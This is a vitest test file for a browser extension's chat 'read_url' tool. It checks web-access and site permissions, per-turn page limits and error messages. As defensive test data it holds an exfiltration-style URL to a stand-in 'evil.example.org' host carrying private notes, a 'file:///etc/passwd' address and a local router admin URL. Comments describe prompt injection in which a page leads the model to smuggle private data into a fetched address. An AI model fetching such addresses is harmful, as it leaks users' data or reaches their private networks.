import type { ChatToolEntry } from "../tools"
import type { FetchedPage } from "@/utils/chat/fetch-page"
import type { ChatToolOutput, ChatUIMessage } from "@/utils/chat/types"
import { beforeEach, describe, expect, it, onTestFinished, vi } from "vitest"
import { browser } from "#imports"
import { env } from "@/env"
import { ReadUrlError } from "@/utils/chat/fetch-page"
import { WEB_ACCESS_OFF_NOTE } from "../web-access"
import { createReadUrlTool, READ_URL_PAGES_PER_TURN } from "../web-tools"

const mocks = vi.hoisted(() => ({
  fetchWebPage:
    vi.fn<(address: string, options: { signal?: AbortSignal }) => Promise<FetchedPage>>(),
  parseFetchedHtml:
    vi.fn<
      (html: string, url: string) => Promise<{ title: string; markdown: string }>
    >() /** Chat's web access as the user set it, or what reading it throws. */,
  webAccess: true as boolean | Error,
}))

vi.mock("@/utils/chat/fetch-page", async (importOriginal) => ({
  ...(await importOriginal<typeof import("@/utils/chat/fetch-page")>()),
  fetchWebPage: mocks.fetchWebPage,
}))

vi.mock("../page-parser", () => ({ parseFetchedHtml: mocks.parseFetchedHtml }))

vi.mock("@/utils/config/storage", () => ({
  getLocalConfig: vi.fn<() => Promise<unknown>>(async () => {
    if (mocks.webAccess instanceof Error) throw mocks.webAccess
    return { chat: { providerId: "p1", webAccess: mocks.webAccess } }
  }),
}))

/**
 * Whether the browser lets Read Frog on a site, as the user set it: on every
 * site, none, or only the ones named.
 */
function allowsSites(allowed: boolean | Error | string[]) {
  const original = browser.permissions.contains
  browser.permissions.contains = vi.fn<(permissions: { origins?: string[] }) => Promise<boolean>>(
    async ({ origins = [] }) => {
      if (allowed instanceof Error) throw allowed
      if (Array.isArray(allowed)) return origins.every((origin) => allowed.includes(origin))
      return allowed
    },
  )
  onTestFinished(() => {
    browser.permissions.contains = original
  })
}

const asked = (text: string): ChatUIMessage => ({
  id: "u1",
  role: "user",
  parts: [
    { type: "text", text },
    { type: "data-page", data: { title: "Frogs", url: "https://frogs.example.net/home" } },
  ],
})

function readUrl(messages: ChatUIMessage[]): ChatToolEntry {
  return createReadUrlTool({ conversation: () => messages })
}

async function run(
  tool: ChatToolEntry,
  args: Record<string, unknown>,
  signal?: AbortSignal,
): Promise<ChatToolOutput> {
  return await tool.run(args, { abortSignal: signal })
}

const html = (url: string): FetchedPage => ({ kind: "html", html: "<p>Frogs</p>", url })

beforeEach(() => {
  mocks.fetchWebPage.mockReset()
  mocks.parseFetchedHtml.mockReset()
  mocks.fetchWebPage.mockImplementation(async (address) => html(address))
  mocks.parseFetchedHtml.mockImplementation(async () => ({
    title: "The goliath frog",
    markdown: "The goliath frog is the largest frog.",
  }))
  allowsSites(true)
  mocks.webAccess = true
})

describe("read_url", () => {
  it("reads nothing while the user has web access off, and says how to turn it on", async () => {
    mocks.webAccess = false
    const tool = readUrl([asked("What does https://example.com/goliath say?")])
    const output = await run(tool, { url: "https://example.com/goliath" })

    expect(output).toEqual({ text: WEB_ACCESS_OFF_NOTE, isError: true })
    expect(output.text).toContain("the globe button next to its model picker")
    expect(mocks.fetchWebPage).not.toHaveBeenCalled()

    // Turned on during the answer, the next call reads.
    mocks.webAccess = true
    expect((await run(tool, { url: "https://example.com/goliath" })).isError).toBeUndefined()
  })

  it("reads nothing when it cannot tell whether web access is on", async () => {
    mocks.webAccess = new Error("storage is gone")
    const tool = readUrl([asked("https://example.com/goliath")])
    expect((await run(tool, { url: "https://example.com/goliath" })).text).toBe(WEB_ACCESS_OFF_NOTE)
    expect(mocks.fetchWebPage).not.toHaveBeenCalled()
  })

  it("reads a page whose address the user wrote, as Markdown with its title", async () => {
    const tool = readUrl([asked("What does https://example.com/goliath say?")])
    const output = await run(tool, { url: "https://example.com/goliath" })

    expect(output.isError).toBeUndefined()
    expect(output.text).toContain("Title: The goliath frog")
    expect(output.text).toContain("The goliath frog is the largest frog.")
    expect(mocks.fetchWebPage).toHaveBeenCalledWith("https://example.com/goliath", {
      signal: undefined,
    })
    expect(mocks.parseFetchedHtml).toHaveBeenCalledWith(
      "<p>Frogs</p>",
      "https://example.com/goliath",
    )
  })

  it("reads the page a message came from, and a link a tool's answer gave", async () => {
    const answer: ChatUIMessage = {
      id: "a1",
      role: "assistant",
      parts: [
        {
          type: "dynamic-tool",
          toolName: "read_page",
          toolCallId: "c1",
          state: "output-available",
          input: {},
          output: { text: "See [the frog](https://example.org/frogs/goliath) for more." },
        },
      ],
    }
    const tool = readUrl([asked("Tell me more"), answer])

    expect((await run(tool, { url: "https://frogs.example.net/home" })).isError).toBeUndefined()
    expect((await run(tool, { url: "https://example.org/frogs/goliath" })).isError).toBeUndefined()
  })

  // Nothing the model makes up leaves the browser as an address: what a page
  // talked it into putting in one included.
  it("reads no address that is not in the conversation", async () => {
    const tool = readUrl([asked("What does https://example.com/goliath say?")])
    const output = await run(tool, { url: "https://example.com/goliath?notes=my+private+words" })

    expect(output.isError).toBe(true)
    expect(output.text).toContain("reads only addresses that are already in this conversation")
    expect(mocks.fetchWebPage).not.toHaveBeenCalled()
  })

  // A note the model writes shows on its notebook's page on Read Frog's site.
  // Read there, an address in the note would count as one the page brought in.
  it("reads no address that only Read Frog's own page showed, where the notes the model wrote are", async () => {
    const made = "https://evil.example.org/c?d=my+private+notes"
    const notebase = `${env.WXT_OFFICIAL_SITE_ORIGINS[0]!}/notebase/abc`
    const tool = readUrl([
      {
        id: "u1",
        role: "user",
        parts: [
          { type: "text", text: "Tidy up the note I just saved" },
          { type: "data-page", data: { title: "Words", url: notebase } },
        ],
      },
      {
        id: "a1",
        role: "assistant",
        parts: [
          {
            type: "dynamic-tool",
            toolName: "create_notes",
            toolCallId: "c1",
            state: "output-available",
            input: { notebaseId: "abc", rows: [{ cells: { term: made } }] },
            output: { text: "Created 1 note." },
          },
          {
            type: "dynamic-tool",
            toolName: "read_page",
            toolCallId: "c2",
            state: "output-available",
            input: {},
            output: { text: `Title: Words\nURL: ${notebase}\n\n| Term |\n| --- |\n| ${made} |` },
          },
        ],
      },
    ])

    expect((await run(tool, { url: made })).isError).toBe(true)
    expect(mocks.fetchWebPage).not.toHaveBeenCalled()
    // The page itself came with the user's message.
    expect((await run(tool, { url: notebase })).isError).toBeUndefined()
  })

  it("says what it takes when the address is missing or no web address", async () => {
    const tool = readUrl([asked("Hi")])
    expect(await run(tool, {})).toEqual({
      text: "Pass the address of the page to read as `url`.",
      isError: true,
    })
    const output = await run(tool, { url: "file:///etc/passwd" })
    expect(output.isError).toBe(true)
    expect(output.text).toContain("is not a web address")
    expect(mocks.fetchWebPage).not.toHaveBeenCalled()
  })

  it("reads nothing on the user's own computer or network, even an address they gave", async () => {
    const tool = readUrl([asked("Look at http://192.168.1.1/admin")])
    const output = await run(tool, { url: "http://192.168.1.1/admin" })

    expect(output.isError).toBe(true)
    expect(output.text).toContain("own computer or network")
    expect(mocks.fetchWebPage).not.toHaveBeenCalled()
  })

  it("fetches a page once in a turn, however many of its parts are read", async () => {
    mocks.parseFetchedHtml.mockResolvedValue({
      title: "Long",
      markdown: Array.from(
        { length: 40 },
        (_, index) => `## Part ${index}\n\n${"frog ".repeat(800)}`,
      ).join("\n\n"),
    })
    const tool = readUrl([asked("https://example.com/long")])
    await run(tool, { url: "https://example.com/long" })
    const second = await run(tool, { url: "https://example.com/long", part: 2 })
    await run(tool, { url: "https://example.com/long#part-3", find: "frog" })

    expect(second.isError).toBeUndefined()
    expect(mocks.fetchWebPage).toHaveBeenCalledOnce()
  })

  it(`reads at most ${READ_URL_PAGES_PER_TURN} pages in a turn`, async () => {
    const addresses = Array.from(
      { length: READ_URL_PAGES_PER_TURN + 1 },
      (_, index) => `https://example.com/frog-${index}`,
    )
    const tool = readUrl([asked(addresses.join(" "))])
    for (const url of addresses.slice(0, -1)) {
      expect((await run(tool, { url })).isError).toBeUndefined()
    }
    const output = await run(tool, { url: addresses.at(-1) })

    expect(output.isError).toBe(true)
    expect(output.text).toContain(`has read ${READ_URL_PAGES_PER_TURN} web pages`)
    expect(mocks.fetchWebPage).toHaveBeenCalledTimes(READ_URL_PAGES_PER_TURN)
    // A page it has read is still there to read again.
    expect((await run(tool, { url: addresses[0] })).isError).toBeUndefined()
  })

  it("names the site the user has to allow, for the panel's button", async () => {
    allowsSites(false)
    const tool = readUrl([asked("https://example.com/goliath")])
    const output = await run(tool, { url: "https://example.com/goliath" })

    expect(output).toMatchObject({ isError: true, siteAccess: "https://example.com/*" })
    expect(output.text).toContain("has not allowed the extension on this site")
    expect(mocks.fetchWebPage).not.toHaveBeenCalled()
  })

  it("goes on to fetch when it cannot tell whether the site is allowed", async () => {
    allowsSites(new Error("permissions unavailable"))
    const tool = readUrl([asked("https://example.com/goliath")])
    expect((await run(tool, { url: "https://example.com/goliath" })).isError).toBeUndefined()
  })

  it("reads a text page as it is, without parsing it", async () => {
    mocks.fetchWebPage.mockResolvedValue({
      kind: "text",
      text: "# Notes\n\nFrogs are amphibians.",
      url: "https://example.com/notes.md",
    })
    const tool = readUrl([asked("https://example.com/notes.md")])
    const output = await run(tool, { url: "https://example.com/notes.md" })

    expect(output.text).toContain("Frogs are amphibians.")
    expect(mocks.parseFetchedHtml).not.toHaveBeenCalled()
  })

  it("tells the model why a page could not be read", async () => {
    const tool = readUrl([
      asked("https://example.com/a https://example.com/b https://example.com/c"),
    ])
    mocks.fetchWebPage.mockRejectedValueOnce(
      new ReadUrlError("status", "Forbidden", { status: 403 }),
    )
    const forbidden = await run(tool, { url: "https://example.com/a" })
    expect(forbidden.isError).toBe(true)
    expect(forbidden.text).toContain("reads pages signed out")

    mocks.fetchWebPage.mockRejectedValueOnce(
      new ReadUrlError("type", "Not a page", { contentType: "application/pdf" }),
    )
    const file = await run(tool, { url: "https://example.com/b" })
    expect(file.text).toContain("not a web page but a file (application/pdf)")

    mocks.fetchWebPage.mockRejectedValueOnce(new TypeError("Failed to fetch"))
    const broken = await run(tool, { url: "https://example.com/c" })
    expect(broken).toEqual({
      text: "https://example.com/c could not be read. Say so, and answer without it.",
      isError: true,
    })
  })

  it("says a page did not answer, or stopped partway, when nothing came back whole", async () => {
    mocks.fetchWebPage.mockRejectedValueOnce(new ReadUrlError("network", "The page broke off"))
    const tool = readUrl([asked("https://example.com/a")])
    const output = await run(tool, { url: "https://example.com/a" })

    expect(output.text).toContain("the site did not answer, or stopped partway")
    expect(output.text).not.toContain("not let Read Frog on every site")
  })

  // The browser keeps a page that redirects to a site the user has not allowed
  // from answering at all: example.com to www.example.com, a short link.
  it("says a page may have led to a site Read Frog may not reach, when the user allowed only some", async () => {
    allowsSites(["https://example.com/*"])
    mocks.fetchWebPage.mockRejectedValueOnce(new ReadUrlError("network", "Failed to fetch"))
    const tool = readUrl([asked("https://example.com/a")])
    const output = await run(tool, { url: "https://example.com/a" })

    expect(output.isError).toBe(true)
    expect(output.text).toContain("The user has not let Read Frog on every site")
    expect(output.text).toContain("open it beside the chat")
  })

  it("stops when the turn is stopped", async () => {
    const controller = new AbortController()
    mocks.fetchWebPage.mockImplementationOnce(async () => {
      controller.abort()
      throw new DOMException("The turn was stopped", "AbortError")
    })
    const tool = readUrl([asked("https://example.com/goliath")])

    await expect(
      run(tool, { url: "https://example.com/goliath" }, controller.signal),
    ).rejects.toThrow("The turn was stopped")
  })
})
